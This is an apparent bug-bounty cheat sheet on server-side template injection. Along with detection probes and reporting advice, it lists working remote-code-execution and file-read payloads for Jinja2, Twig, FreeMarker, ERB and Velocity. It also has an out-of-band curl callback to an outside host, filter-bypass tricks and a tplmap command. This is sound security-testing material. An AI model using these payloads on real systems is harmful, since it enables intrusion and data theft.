# SSTI — Server-Side Template Injection

## Overview
SSTI occurs when user input is embedded directly into a server-side template engine and evaluated. This can lead to RCE depending on the template engine and sandbox configuration.

---

## Why It Happens
- Developers use template engines to dynamically render content and pass user input directly into the template string rather than as a variable
- Example (vulnerable): `render("Hello " + username)` instead of `render("Hello {{ username }}", {username: username})`
- Custom template implementations without sandbox restrictions
- Template engines with insufficient sandboxing

---

## Testing Mindset
- SSTI often lurks in: error pages, email templates, notification messages, custom report names, profile fields displayed in rendered content
- The key question: is my input *evaluated* (math executes) or just *reflected* (math shown as text)?
- Different engines use different delimiters — probe for all common ones
- SSTI in a sandboxed context may still allow file read or environment variable disclosure

---

## Where To Test
- Custom 404/error pages that echo URL or parameters
- Email subject/body templates (marketing, transactional)
- PDF generation from user-controlled templates
- Report/export naming fields
- Profile "bio" or "display name" fields rendered server-side
- CMS/page builder templates
- Notification message templates
- API response formatting templates

---

## Testing Methodology

### Step 1 — Inject Detection Probes
Inject math expressions that differ between evaluation and reflection:
```
{{7*7}}          → 49 (Jinja2, Twig, some others)
${7*7}           → 49 (FreeMarker, Thymeleaf, EL)
<%= 7*7 %>       → 49 (ERB/Ruby)
#{7*7}           → 49 (Ruby interpolation)
*{7*7}           → 49 (Thymeleaf)
{{7*'7'}}        → 7777777 (Jinja2 — multiplies string)
                 → 49 (Twig — numeric multiplication)
```
If the response contains `49` (or `7777777`) instead of the literal string `{{7*7}}`, SSTI is confirmed.

### Step 2 — Identify the Template Engine
Use engine-specific probes:
```
{{7*'7'}}     → "7777777" = Jinja2 | "49" = Twig
${class.getClass()}  → Java-based (FreeMarker/Spring EL)
<%= system("id") %>  → ERB (Ruby)
#{7*7}        → Ruby/HAML
```

Use the [PortSwigger decision tree](https://portswigger.net/web-security/server-side-template-injection#how-do-server-side-template-injection-vulnerabilities-arise) to narrow down the engine.

### Step 3 — Exploit by Engine

**Jinja2 (Python):**
```python
# RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0]}}
# File read
{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}
```

**Twig (PHP):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
```

**FreeMarker (Java):**
```java
${"freemarker.template.utility.Execute"?new()("id")}
```

**ERB (Ruby):**
```ruby
<%= `id` %>
<%= File.open('/etc/passwd').read %>
```

**Velocity (Java):**
```java
#set($x='')##
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
#set($ex=$rt.getRuntime().exec('id'))
```

**Pebble (Java):**
```java
{% for i in "".class.forName("java.lang.Runtime").getMethods() %}
  {{ i.getName() }}
{% endfor %}
```

### Step 4 — Blind SSTI
If output is not reflected, use time delays or OOB callbacks:
```python
# Jinja2 — time delay (blind)
{{''.__class__.__mro__[1].__subclasses__()[396]('sleep 5',shell=True,stdout=-1).communicate()}}

# OOB callback
{{config.__class__.__init__.__globals__['os'].popen('curl http://collaborator.net').read()}}
```

---

## Filter / WAF / Validation Bypass

Template-engine sandboxes and blocklists are routinely escaped by walking the object graph with allowed primitives.

- **Attribute-access alternatives**: `request|attr('application')`, `['__cl'+'ass__']`, `|attr('\x5f\x5fclass\x5f\x5f')` to dodge literal `__class__`/`__globals__` filters.
- **String reconstruction**: build blocked words with concatenation, `chr()`/`char`, hex/unicode escapes, or list-join so `os`/`system` never appears verbatim.
- **Jinja2 sandbox escape**: pivot via `cycler`, `joiner`, `namespace`, or `lipsum.__globals__['os']` when `()` or dunders are partly filtered.
- **Freemarker / Velocity / Twig** equivalents: `new()`, `exec()`, `.getClass().forName()` chains, `_self.env.registerUndefinedFilterCallback`.
- **Blind SSTI**: when output is suppressed, confirm via time delay or OOB callback instead of reflected math.
- **Context breakouts**: close the surrounding tag/filter (`}}`, `%>`, `#end`) before injecting, and test both `{{ }}` and `${ }` syntaxes.

---

## Practical Test Cases

- `name={{7*7}}` in profile → does page show `49`?
- Email subject: `{{config}}` → does confirmation email reveal Flask config?
- URL path: `/page/{{7*7}}` → does 404 error render `49`?
- `${7*7}` in search query reflected in "No results for ${7*7}"
- `<%= 7*7 %>` in any field
- `{{''.__class__}}` → reveals Python class = Jinja2 confirmed
- Report name field: `{{config.__class__.__init__.__globals__}}`
- `{{request.environ}}` → reveals server environment variables

---

## Burp Suite Testing

- **Scanner**: detects basic SSTI via math probe injection
- **Repeater**: manually test each template syntax variant
- **Intruder**: inject SSTI probe wordlist across multiple parameters simultaneously

---

## Automation Ideas

- `tplmap` — automatic SSTI detection and exploitation
  ```bash
  python tplmap.py -u "https://target.com/page?name=*"
  ```
- Burp active scan covers basic SSTI
- Manual probing is most reliable — automate only for detection, not exploitation

---

## Common Developer Mistakes

- Using template rendering with user input as the *template string* rather than a *variable*
- Custom template parsers that `eval()` user-supplied format strings
- Python f-strings with user input: `f"Hello {user_input}"` (not SSTI but related)
- Jinja2 `render_template_string(user_input)` — the classic vulnerability

---

## Real Bug Bounty Scenarios

- **Error page SSTI**: 404 error page renders `{{7*7}}` as `49` — Jinja2 SSTI → RCE via subprocess
- **Email template**: marketing platform allows custom email subjects; `{{config}}` returns full Flask configuration including secret key
- **PDF generator**: `name` field in PDF template accepts `{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}` → file read

---

## Chaining Opportunities

- **SSTI → RCE**: most high-severity SSTI leads to command execution
- **SSTI → File Read**: read `/etc/passwd`, source code, config files
- **SSTI → Environment Variable Disclosure**: cloud credentials, API keys
- **SSTI → SSRF**: make server-side HTTP requests to internal services

---

## Reporting Notes

- **Impact**: RCE, file read, sensitive data disclosure
- **Evidence**: `{{7*7}}` returning `49` confirms evaluation; `id` command output confirms RCE
- **Severity**: P1 for RCE; P2 for file read/env disclosure; P3 for confirmed injection without exploitation

---

## References

- [PortSwigger SSTI](https://portswigger.net/web-security/server-side-template-injection)
- [tplmap](https://github.com/epinna/tplmap)
- [PayloadsAllTheThings SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
